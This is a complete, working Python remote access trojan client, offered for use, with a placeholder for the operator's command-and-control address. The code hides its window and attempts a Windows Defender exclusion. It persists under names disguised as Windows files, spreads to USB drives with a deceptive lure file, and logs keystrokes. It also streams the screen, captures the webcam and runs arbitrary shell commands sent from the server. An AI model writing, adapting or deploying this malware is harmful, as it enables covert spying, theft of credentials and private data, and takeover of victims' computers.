import socket
import subprocess
import os
import sys
import threading
import json
import time
import struct
import cv2
import mss
import pynput
from pynput.keyboard import Key, Listener
import ctypes
import string
import shutil
import getpass
import platform

# --- STEALTH & EVASION ---
if sys.platform == 'win32':
    # Hide Console Window
    ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
    
    # Attempt to add Windows Defender Exclusion (Requires Admin)
    try:
        subprocess.run(['powershell', '-Command', 'Add-MpPreference -ExclusionPath "C:\\Users"'], 
                       creationflags=subprocess.CREATE_NO_WINDOW, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except:
        pass

class RATClient:
    def __init__(self, host='127.0.0.1', port=4444):
        self.host = host
        self.port = port
        self.sock = None
        self.keylog_buffer = ""
        self.keylogger_running = False
        self.screen_streaming = False
        
    def connect(self):
        while True:
            try:
                self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                self.sock.connect((self.host, self.port))
                break
            except:
                time.sleep(5)
                
    def send_data(self, msg_type, data):
        header = struct.pack('>BI', msg_type, len(data))
        self.sock.sendall(header + data)

    def send_text(self, text):
        self.send_data(0x01, text.encode('utf-8'))

    def send_image(self, img_bytes):
        self.send_data(0x02, img_bytes)
        
    def get_sysinfo(self):
        user = getpass.getuser()
        hostname = platform.node()
        os_info = f"{platform.system()} {platform.release()}"
        return f"{hostname}|{user}|{os_info}"

    def persistence(self):
        if sys.platform == 'win32':
            try:
                appdata = os.environ['APPDATA']
                dest = os.path.join(appdata, 'svchost_update.exe')
                if not os.path.exists(dest):
                    shutil.copy(sys.executable, dest)
                    # Set Hidden and System attributes
                    subprocess.run(['attrib', '+h', '+s', dest], creationflags=subprocess.CREATE_NO_WINDOW)
                    
                import winreg
                key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_ALL_ACCESS)
                winreg.SetValueEx(key, "WindowsUpdate", 0, winreg.REG_SZ, dest)
                winreg.CloseKey(key)
            except:
                pass

    def spread_usb(self):
        if sys.platform == 'win32':
            drives = []
            bitmask = ctypes.windll.kernel32.GetLogicalDrives()
            for letter in string.ascii_uppercase:
                if bitmask & 1:
                    drives.append(letter + ":\\")
                bitmask >>= 1
            
            for drive in drives:
                if ctypes.windll.kernel32.GetDriveTypeW(drive) == 2: # Removable
                    try:
                        dest = os.path.join(drive, "Documents.exe")
                        shutil.copy(sys.executable, dest)
                        subprocess.run(['attrib', '+h', dest], creationflags=subprocess.CREATE_NO_WINDOW)
                        
                        # Create LNK spoof or autorun
                        with open(os.path.join(drive, "READ_ME.txt"), "w") as f:
                            f.write("Error: File corrupted. Please run Documents.exe to recover data.")
                    except:
                        pass

    def start_keylogger(self):
        if self.keylogger_running:
            return
            
        self.keylogger_running = True
        
        def on_press(key):
            try:
                k = str(key.char)
            except:
                if key == Key.space: k = ' '
                elif key == Key.enter: k = '\n'
                elif key == Key.tab: k = '[TAB]'
                else: k = f'[{key.name}]'
                
            self.keylog_buffer += k
            if len(self.keylog_buffer) > 50:
                self.send_data(0x03, self.keylog_buffer.encode('utf-8'))
                self.keylog_buffer = ""

        def run_listener():
            with Listener(on_press=on_press) as listener:
                listener.join()

        threading.Thread(target=run_listener, daemon=True).start()
        self.send_text("[*] Keylogger initialized.")

    def stream_screen(self):
        self.screen_streaming = True
        with mss.mss() as sct:
            monitor = sct.monitors[1] # Primary monitor
            while self.screen_streaming:
                try:
                    img = sct.grab(monitor)
                    # Convert to numpy, then to JPEG
                    frame = cv2.cvtColor(cv2.resize(cv2.cvtColor(img, cv2.COLOR_BGRA2BGR), (800, 450)), cv2.COLOR_BGR2RGB)
                    _, buffer = cv2.imencode('.jpg', frame, [cv2.IMWRITE_JPEG_QUALITY, 50])
                    self.send_image(buffer.tobytes())
                    time.sleep(0.05) # ~20 FPS
                except:
                    break

    def snap_webcam(self):
        cap = cv2.VideoCapture(0)
        if cap.isOpened():
            ret, frame = cap.read()
            if ret:
                # Resize to save bandwidth
                frame = cv2.resize(frame, (640, 480))
                _, buffer = cv2.imencode('.jpg', frame, [cv2.IMWRITE_JPEG_QUALITY, 70])
                self.send_image(buffer.tobytes())
            cap.release()
        else:
            self.send_text("[-] No webcam detected.")

    def execute_shell(self, cmd):
        try:
            output = subprocess.run(cmd, shell=True, capture_output=True, text=True, creationflags=subprocess.CREATE_NO_WINDOW)
            res = output.stdout + output.stderr
            if not res: res = "[Command executed successfully, no output]"
            self.send_text(res)
        except Exception as e:
            self.send_text(f"[-] Shell Error: {e}")

    def listen(self):
        # Send initial sysinfo
        self.sock.send(self.get_sysinfo().encode('utf-8'))
        
        buffer = ""
        while True:
            try:
                data = self.sock.recv(4096).decode('utf-8')
                if not data:
                    break
                buffer += data
                
                while '\n' in buffer:
                    line, buffer = buffer.split('\n', 1)
                    if not line: continue
                    
                    req = json.loads(line)
                    cmd = req.get('cmd')
                    
                    if cmd == 'shell':
                        self.send_text("[*] Interactive shell not implemented in this stub. Use 'custom_shell'.")
                    elif cmd == 'custom_shell':
                        self.execute_shell(req.get('args'))
                    elif cmd == 'webcam':
                        self.snap_webcam()
                    elif cmd == 'screen_start':
                        if not self.screen_streaming:
                            threading.Thread(target=self.stream_screen, daemon=True).start()
                    elif cmd == 'screen_stop':
                        self.screen_streaming = False
                    elif cmd == 'keylog':
                        self.start_keylogger()
                    elif cmd == 'files':
                        files = "\n".join(os.listdir('.'))
                        self.send_text(f"[*] Current Directory: {os.getcwd()}\n{files}")
                    elif cmd == 'sysinfo':
                        self.send_text(self.get_sysinfo().replace('|', '\n'))
                    elif cmd == 'spread':
                        self.spread_usb()
                        self.send_text("[*] USB Spread executed.")
                    elif cmd == 'kill':
                        self.sock.close()
                        sys.exit(0)
                        
            except Exception as e:
                break

    def run(self):
        self.persistence()
        self.connect()
        self.listen()

if __name__ == "__main__":
    # CHANGE THIS TO YOUR C2 SERVER IP
    C2_IP = "127.0.0.1" 
    C2_PORT = 4444
    
    client = RATClient(host=C2_IP, port=C2_PORT)
    client.run()